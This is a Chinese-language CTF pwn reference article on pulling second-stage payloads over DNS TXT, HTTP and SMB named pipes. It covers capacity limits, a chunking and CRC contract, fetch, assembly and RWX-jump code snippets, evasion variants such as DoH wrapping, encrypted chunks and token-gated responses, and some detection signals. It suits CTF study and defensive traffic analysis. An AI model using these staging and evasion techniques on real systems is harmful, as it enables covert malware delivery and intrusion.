---
title: "CTF Pwn - 网络 Stage：DNS/HTTP/SMB"
categories: ["pwn"]
topics:
  - "分片契约与幂等重放"
  - "DNS TXT 通道的硬上限"
  - "HTTP header/cookie/body 塞法"
  - "SMB 命名管道取数"
  - "取数原语到执行的最小闭环"
signals:
  - "目标只给一个 32 字节以内的首阶段载荷，其余靠外连拉取"
  - "抓包看到 53/80/443/445 的规律性小请求与长回包"
  - "附件里出现 DnsQuery、WinHttp、CreateNamedPipe 等导入"
  - "shellcode 里出现 base64/hex 字符表与 CRC 常数"
  - "seccomp 只放开 read/write/recvfrom，没有 open/execve"
  - "题目给出域名、TXT 记录或一个自建 HTTP 服务端脚本"
  - "重试与退避逻辑出现在样本中，说明通道可能丢包"
load_when: "目标需要从网络分片取第二阶段，或需要在 DNS/HTTP/SMB 三种通道之间取舍时加载本文"
---

# CTF Pwn - 网络 Stage：DNS/HTTP/SMB

> **适用版本**：Windows 10 21H2–11 24H2/25H2、Linux 5.15–6.12、BIND 9.18–9.20、Unbound 1.19+、Samba 4.19+、curl 8.x / WinHTTP 10.0
> **最后更新**：2026-12-14
> **覆盖**：DNS TXT / HTTP header / SMB 命名管道三条取数通道的容量上限、分片契约、拼装与触发
> **参考**：RFC 1035、RFC 8484、MITRE T1071.004
> **边界**：stage 在内存内的拼装、解密与跳转见 `pwn-shellcode-staged-loader.md`，命名管道本身的 IPC 语义与权限模型见 `pwn-windows-named-pipe.md`，本文只讨论"怎么把字节从网络搬到目标进程"

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

先算容量，再谈通道。所有判据最后都归到一句：**这条通道一次能可靠搬运多少字节**。

| 看到什么 | 意味着什么 | 下一步 |
| --- | --- | --- |
| 首阶段 ≤32 字节且含 `recv`/`read` 循环 | 典型两阶段：第一段只负责拉取 | 先确定它写到哪块内存，再看有没有 `mprotect` |
| 出站只有 53 端口，且查询名是长随机串 | DNS 隧道或 TXT 取数，按 label 分片 | 用 `tcpdump -vv -s0 port 53` 看 TXT 是否多字符串 |
| 响应 TXT 记录里是一串可打印 ASCII | 数据被 base32/hex 编码后塞进字符-串 | 抓出原文，按 255 字节边界切开再解码 |
| 请求里 `User-Agent`/`Cookie` 长度异常且规律 | HTTP header 通道，数据在 header 而非 body | 对比多次请求，找序号字段与校验字段 |
| 445 端口上有 `\\.\pipe\` 形式的访问 | SMB 命名管道取数，常见于内网横向 | 用 `smbclient` 或 impacket 直连管道名复现 |
| 首阶段带指数退避与重试计数 | 通道不可靠，或作者预期会被丢包/限速 | 复现时按同样节奏发包，否则服务端逻辑对不上 |
| seccomp 只允许 `read`/`write`/`exit` | 取数后不能 `execve`，只能 orw 或自解码执行 | 把 stage2 设计成位置无关、只用已放开的系统调用 |
| 题目给了域名与"TXT 记录已配置"提示 | 出题人把 stage2 放在 DNS 里，且很可能分多条 | 先 `dig TXT` 全量拉下来，注意多条记录的拼接顺序 |
| 回包长度固定在 4 KB 或 8 KB 整倍数 | 服务端按固定块发送，尾部可能补零或补 padding | 用长度字段而非 EOF 判定结束，避免把 padding 当代码 |

补充两条：其一，出现 `Content-Length` 与实际 body 不一致时，优先怀疑分块传输（`Transfer-Encoding: chunked`）；其二，Windows 上若样本只导入 `winhttp.dll` 而不导入 `wininet.dll`，说明作者刻意避开 WinINet 的缓存与代理配置，取证时应当去 `%LOCALAPPDATA%` 找残留。

## 核心知识点

### 分片契约：序号、长度、校验、幂等

任何跨网络的 stage 都需要四个字段：`index`（第几片）、`total`（共几片）、`len`（本片有效长度）、`crc`（本片校验）。缺一个就会在丢包或乱序时拼出垃圾。

工程上还有两条隐含要求：**幂等**（同一片重发不改变结果）与**可重放**（整轮取数可以用同一组参数再跑一次）。CTF 里出题人常把 `total` 藏在第一片的头部，或者在 DNS 里用记录顺序隐式表达，读错就会少拼一段。

### DNS TXT 通道：255 字节字符-串与 1232 字节 UDP 上限

RFC 1035 把 TXT 的 RDATA 定义为一串 `<character-string>`，**每个字符串上限 255 字节**，多条字符串可以出现在同一条记录里，解析器按顺序拼接。因此单条 TXT 记录的有效载荷上限远小于直觉中的 64 KB：实践里按 255 字节切，并在每条记录内再切一层。

传输层还有第二个上限：无 EDNS0 时 UDP 响应只有 512 字节；开了 EDNS0 后，DNS Flag Day 2020 起业界推荐 1232 字节，超过就容易分片或被中间设备丢弃。这意味着**一次查询实际能带回 1 KB 出头**，stage2 稍大就要多条记录、多轮查询。

查询名方向（上行）另有一套约束：单个 label ≤63 字节，完整域名 ≤255 字节，所以用域名传数据时每包有效载荷通常不到 200 字节。

### HTTP 通道：header、cookie、body 三种塞法

- **header 塞法**：数据放在 `User-Agent`、`X-*` 自定义头或 `Referer` 里。优点是"请求本身就是载荷"，服务端不需要额外路由；缺点是常见反代对单行 header 有 4–8 KB 限制（nginx `large_client_header_buffers` 默认 4×8k），且 header 会被大量日志系统完整记录。
- **cookie 塞法**：`Cookie` 值通常受浏览器 4 KB 限制，但原生程序自己发请求时没有这个约束，只受服务端 header 上限约束。适合"需要看起来像正常会话"的场景。
- **body 塞法**：最干净，容量只受服务端 `client_max_body_size` 限制。缺点是 POST body 在网络设备上更容易被内容检查。

上行（把数据送出去）与下行（把 stage 取回来）要分开算预算：下行可以靠 `Range` 请求分段拿，上行只能靠 URL 路径或 header。

### SMB 命名管道通道

命名管道的路径形如 `\\.\pipe\<name>`，服务端用 `CreateNamedPipe` 建、客户端用 `CreateFile` 打开，之后就是普通的 `ReadFile`/`WriteFile`。走 SMB（445/TCP）时，管道名会出现在 SMB2 的 `CREATE` 请求里，这是最直接的取证点。

工程上的优势是**双向、有序、无长度上限**（受事务大小约束），所以它常被用来替代 HTTP 做"命令与结果"通道；劣势是必须已有 SMB 会话与凭据，横向场景之外很难直接用。

### 时效性：当前版本窗口与失效分层

| 通道或机制 | 引入与生效窗口 | 当前状态 | 被谁取代或备注 |
| --- | --- | --- | --- |
| 明文 DNS TXT 取数 | 一直可用 | 可用，但在企业网常被 DNS 安全网关拦 | 被 DoH/DoT 部分取代 |
| EDNS0 + 1232 字节 | RFC 6891（2013）起，2020 后成为推荐值 | 可用 | 未变，超限仍走 TCP 重试 |
| DoH（RFC 8484） | 2018 定稿，Chrome/Firefox 2019–2021 陆续默认 | 条件可用：需目标信任 DoH 端点证书 | 取代明文 DNS 的主因之一 |
| 明文 HTTP header 取数 | 一直可用 | 条件可用：TLS 拦截与 header 日志使其易暴露 | 被 HTTPS + body 取代 |
| SMB1 命名管道 | 一直可用 | 已封堵：SMB1 在 Win10 1709 后默认不安装 | 由 SMB2/3 取代 |
| SMB2/3 命名管道 | Vista/2008 起 | 可用，需凭据 | 未取代 |
| 明文 HTTP 上的 EICAR 式特征分片 | — | 已封堵：主流网关做多段重组检测 | 被加密分片取代 |

判定口径：2025–2026 的环境里，明文 DNS 与明文 HTTP 都默认"被看见"，真正难拦的是 **DoH/DoT + 加密 body**；而 SMB 管道的门槛不在传输而在凭据。

### 检测面：从流量到进程

三条通道各有稳的特征：DNS 侧是"高频 TXT + 长查询名 + 同一 NS 的规律间隔"；HTTP 侧是"固定 UA 变体 + Cookie 长度整齐 + 没有静态资源请求"；SMB 侧是"非管理工具的管道名 + 同一会话反复读写"。进程侧则统一落在"取数后立刻出现 RWX 或 `mprotect(PROT_EXEC)`"这一跳上，这也是 CTF 里最容易被 `checksec`/`seccomp-tools` 提前暴露的一步。

## 攻击链与解题流程

### Step 1：量出通道预算

**目的**：先算出"一次请求能可靠带回多少字节"，避免按错误分片写解码器。

**命令**：

```bash
dig +short TXT stage.example.ctf | head -5
dig +bufsize=1232 TXT stage.example.ctf +ignore | awk '{print length($0)}'
tcpdump -ni any -vv -s0 'port 53 and udp' -c 5
```

**失败分支**：`dig` 返回 `Truncated, retrying in TCP` → 说明响应超过 UDP 上限，程序必须能回落到 TCP 查询；若 `dig` 直接超时，先确认目标 DNS 是否为内网解析器（`cat /etc/resolv.conf`），再决定是否改用 `@8.8.8.8` 直查。

### Step 2：建立最小取数原语

**目的**：用最短的代码把"取一片"跑通，再谈拼装。

**命令**：

```python
import socket, struct
def fetch(host, port, idx, total):
    s = socket.create_connection((host, port), timeout=3)
    s.sendall(b"GET /stage/%d/%d HTTP/1.0\r\nHost: %s\r\n\r\n" % (idx, total, host.encode()))
    body = b""
    while True:
        chunk = s.recv(0x1000)
        if not chunk:
            break
        body += chunk
    s.close()
    return body.split(b"\r\n\r\n", 1)[1] if b"\r\n\r\n" in body else body
print(len(fetch("127.0.0.1", 8080, 0, 8)))
```

**失败分支**：返回空 body → 检查是不是 `Transfer-Encoding: chunked`（需要自己解 chunk 头），或者服务端要求 `Connection: keep-alive`；若返回 403/404，说明分片路径不是 `/stage/<idx>/<total>`，回去抓一次真实请求对照。

### Step 3：实现分片拼装与校验

**目的**：把 N 个片段按契约拼成完整 stage，并在校验失败时定位到具体片。

**命令**：

```python
import zlib, struct
def assemble(parts):
    buf = bytearray()
    for i, p in enumerate(parts):
        idx, total, ln = struct.unpack("<HHI", p[:8])
        crc, = struct.unpack("<I", p[8:12])
        data = p[12:12 + ln]
        assert idx == i, f"序号错位: 期望 {i} 实得 {idx}"
        assert zlib.crc32(data) == crc, f"第 {idx} 片校验失败"
        buf += data
    return bytes(buf)
```

**失败分支**：`zlib.crc32` 不匹配 → 先确认 CRC 是小端 32 位、是否包含长度字段；序号错位 → 通道乱序，需要按 `idx` 排序而不是按到达顺序拼接。

### Step 4：落到可执行内存并跳转

**目的**：把拼好的字节搬到可执行页，且不引入额外依赖。

**命令**：

```python
from pwn import *
context.arch = "amd64"
stage = assemble(parts)
assert len(stage) < 0x20000
# 最小原语：申请 RWX → 写入 → 跳到首字节（真实题目里通常还要 mprotect 分两步）
io.send(p64(RWX_ADDR) + p32(len(stage)))
io.send(stage)
io.sendline(b"run")
```

**失败分支**：跳到首字节即 SIGSEGV → 多半是 RWX 页没真正可执行（Windows 上 `VirtualAlloc` 只给了 `PAGE_READWRITE`），补齐执行权限；若 segfault 地址是 `0x0`，说明 stage 头部有 12 字节契约字段没被剥掉。

### Step 5：验证与收敛

**目的**：确认可重复、可观测，且知道自己在流量上留下了什么。

**命令**：

```bash
for i in 1 2 3; do python3 exp.py 2>&1 | tail -2; done
tshark -r cap.pcapng -Y 'dns.qry.name contains "stage"' -T fields -e dns.qry.name | wc -l
```

**失败分支**：三次结果不一致 → 通道有缓存或服务端有一次性 token，需要每次重建会话；`tshark` 数出来的查询数远大于预期 → 解码器在重试，说明分片契约与服务端不一致，回去对齐 `total`。

## 常见变体与绕过

1. **DNS 单记录多字符串**：一条 TXT 里放多个 255 字节字符串，解析器自动拼接。失效条件：部分解析器只返回第一个字符串，需实测。
2. **DNS 域名上行**：把数据编码进 label（每 label ≤63 字节），适合"只能出不能回"的场景。失效条件是完整域名 255 字节上限。
3. **DoH 封装**：`POST /dns-query` + `application/dns-message`（RFC 8484），把 DNS 流量藏进 443。失效条件：目标不信任企业根证书或强制走内网 DNS。
4. **HTTP header 分片**：把序号编进 `X-Stage-Idx`，数据放 `Cookie`。失效条件：反代单行 header 上限。
5. **HTTP Range 分段**：`Range: bytes=a-b` 拉同一文件的多个区间，服务端日志看起来像断点续传。失效条件：CDN 不缓存或不支持 Range。
6. **SMB 命名管道**：`\\.\pipe\<name>` 双向取数。失效条件：无凭据、SMB 被防火墙封、SMB1 已移除。
7. **邮件/其它应用层协议夹带**：把 base64 塞进 SMTP 头或 IMAP 草稿。失效条件：出站 25/143 被拦。
8. **UDP 裸协议自建**：自定义端口 + 固定 magic 头。失效条件：出口只放行 53/80/443。
9. **分片加密后再编码**：每片单独 AES-CTR，密钥由首阶段内置。失效条件：密钥在内存里可被 dump，检测侧靠熵。
10. **在响应里塞入诱导性内容**：服务端对可疑请求返回正常页面，只有带正确 token 才回 stage。失效条件：token 泄露或被爆破。

## 工具与脚本模板

1. `dig +short TXT <name>`：最快确认 TXT 是否存在、有几条。
2. `dig +bufsize=1232 +ignore`：显式测试 EDNS0 路径，观察是否回落 TCP。
3. `tcpdump -ni any -vv -s0 port 53`：抓 DNS 全量，注意 `-s0` 否则截断。
4. `tshark -r x.pcapng -Y 'dns' -T fields -e dns.qry.name`：批量提取查询名做统计。
5. `curl -sv --http1.1`：看 header 与 body 的边界到底在哪。
6. `nc -lvnp 8080`：搭一个最小服务端，验证客户端分片逻辑。
7. `socat TCP-LISTEN:8080,reuseaddr,fork EXEC:./stage_server.sh`：把脚本挂成服务。
8. `smbclient //host/share -U user%pass`：验证 SMB 可达性。
9. `impacket-smbclient` / `impacket-psexec`：更细粒度地打开命名管道。
10. `mitmproxy`：改包重放，验证分片序号与校验字段。
11. `pwntools.remote()` + `recvn`：在 exploit 脚本里内联取数。
12. `seccomp-tools dump`：确认取数后还有哪些系统调用可用。

```python
#!/usr/bin/env python3
# stage_chunker.py — 只读分片器：把本地 stage 切成 DNS/HTTP 可承载的块并自检
# 用法: python3 stage_chunker.py stage.bin --chunk 200 --dns
import argparse
import base64
import sys
import zlib


def build_chunks(blob, size):
    """按固定大小切片，每片前缀 <idx:2><total:2><len:4><crc:4>，小端。"""
    total = (len(blob) + size - 1) // size
    if total > 0xFFFF:
        sys.exit("分片过多，减小 chunk 或压缩 stage")
    out = []
    for idx in range(total):
        part = blob[idx * size:(idx + 1) * size]
        head = idx.to_bytes(2, "little") + total.to_bytes(2, "little")
        head += len(part).to_bytes(4, "little") + zlib.crc32(part).to_bytes(4, "little")
        out.append(head + part)
    return out


def dns_labels(chunk):
    """把一片编成 DNS 安全的 base32 文本，并按 255 字节切成字符-串。"""
    text = base64.b32encode(chunk).decode().rstrip("=").lower()
    return [text[i:i + 255] for i in range(0, len(text), 255)]


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("path")
    ap.add_argument("--chunk", type=int, default=200, help="每片原始字节数")
    ap.add_argument("--dns", action="store_true", help="额外打印 base32 后的字符-串长度")
    args = ap.parse_args()

    blob = open(args.path, "rb").read()
    chunks = build_chunks(blob, args.chunk)
    print(f"[*] stage={len(blob)}B chunk={args.chunk}B total={len(chunks)}")
    for i, c in enumerate(chunks):
        line = f"    #{i:04d} wire={len(c)}B crc=ok"
        if args.dns:
            strs = dns_labels(c)
            line += f" strings={len(strs)} max={max(len(s) for s in strs)}"
            assert all(len(s) <= 255 for s in strs), "存在超过 255 字节的字符-串"
        print(line)
    # 自检：按契约重拼，必须与原文逐字节一致
    rebuilt = b"".join(c[12:] for c in chunks)
    assert rebuilt == blob, "重拼结果与原文不一致"
    total_udp = sum(len(c) for c in chunks)
    print(f"[*] 自检通过；明文合计 {total_udp}B，按 1232B UDP 上限需 {-(-total_udp // 1232)} 轮")


if __name__ == "__main__":
    main()
```

## 易错点与验证

| 错误现象 | 根因 | 验证方法 |
| --- | --- | --- |
| TXT 只拿到第一条字符串，后半段丢失 | 解析器按第一个 `<character-string>` 截断 | 用 `dig` 原始输出看是否有多段引号；换解析器复测 |
| UDP 响应被截断成 TCP 重试 | 响应超过 512/1232 字节，触发 TC 位 | `dig +ignore` 看是否出现 `Truncated` |
| 拼装后 stage 头部 4 字节是乱码 | 只剥了 CRC 没剥 `len`，或结构体对齐不同 | 打印首 16 字节与契约表逐字段对照 |
| 每片都能取到但总长度对不上 | 服务端对最后一片补零，长度字段没生效 | 用 `len` 字段截断而不是靠 EOF |
| SMB 管道打开失败但端口通 | 管道名大小写或前缀错，或缺 `\\.\pipe\` | `smbclient -L` 后再 `-c 'ls'` 试管道 |
| 取数成功但执行崩在第一条指令 | stage 是 PIC 但被加载到非预期基址，或架构不匹配 | `file` 看架构；gdb `x/4i $pc` 对首字节 |
| 抓包看到重试但脚本里没写重试 | 传输层（TCP RST/ICMP）或代理在重试 | 对齐服务端日志时间戳，看是谁发起 |

## 进阶方向

- **加密分片与密钥协商**：首阶段只带一个 X25519 公钥，stage2 用会话密钥解，规避熵检测的下限问题。
- **通道复用**：同一 TCP 连接上先跑命令协议再跑 stage，减少连接数特征；与 `pwn-shellcode-staged-loader.md` 的"内存内拼装"配合。
- **DNS 侧信道容量建模**：把 label/记录数/UDP 上限三者做成容量表，作为分片参数选择器。
- **检测侧反推**：从 `tshark` 的会话统计反推分片策略，是做流量侧规则最快的路径。
- **命名管道的权限面**：管道的 DACL 与模拟级别决定能否跨会话读取，见 `pwn-windows-named-pipe.md`。
- **与加载器衔接**：取数完成后的映射、权限切换与跳转，交给加载器专题，避免本文越界。

## 参考来源

- RFC 1035《DOMAIN NAMES - IMPLEMENTATION AND SPECIFICATION》，TXT 与 label 长度约束的原始定义，<https://www.rfc-editor.org/rfc/rfc1035.html>（访问于 2026-12-14）
- RFC 8484《DNS Queries over HTTPS (DoH)》，`application/dns-message` 与 POST 语义，<https://www.rfc-editor.org/rfc/rfc8484.html>（访问于 2026-12-14）
- ISC KB AA-00356：TXT/SPF 记录"单字符串不超过 255 字符"的厂商说明，<https://kb.isc.org/docs/aa-00356>（访问于 2026-12-14）
- MITRE ATT&CK T1071.004 Application Layer Protocol: DNS，<https://attack.mitre.org/techniques/T1071/004/>（访问于 2026-12-14）
- MITRE ATT&CK T1071.001 Application Layer Protocol: Web Protocols，<https://attack.mitre.org/techniques/T1071/001/>（访问于 2026-12-14）
- MITRE ATT&CK T1021.002 Remote Services: SMB/Windows Admin Shares，<https://attack.mitre.org/techniques/T1021/002/>（访问于 2026-12-14）
- MITRE ATT&CK T1572 Protocol Tunneling，<https://attack.mitre.org/techniques/T1572/>（访问于 2026-12-14）
- Active Countermeasures：TXT 记录滥用做 DNS C2 的实测分析，<https://activecountermeasures.com/malware-of-the-day-txt-record-abuse-in-dns-c2-joker-screenmate>（访问于 2026-12-14）
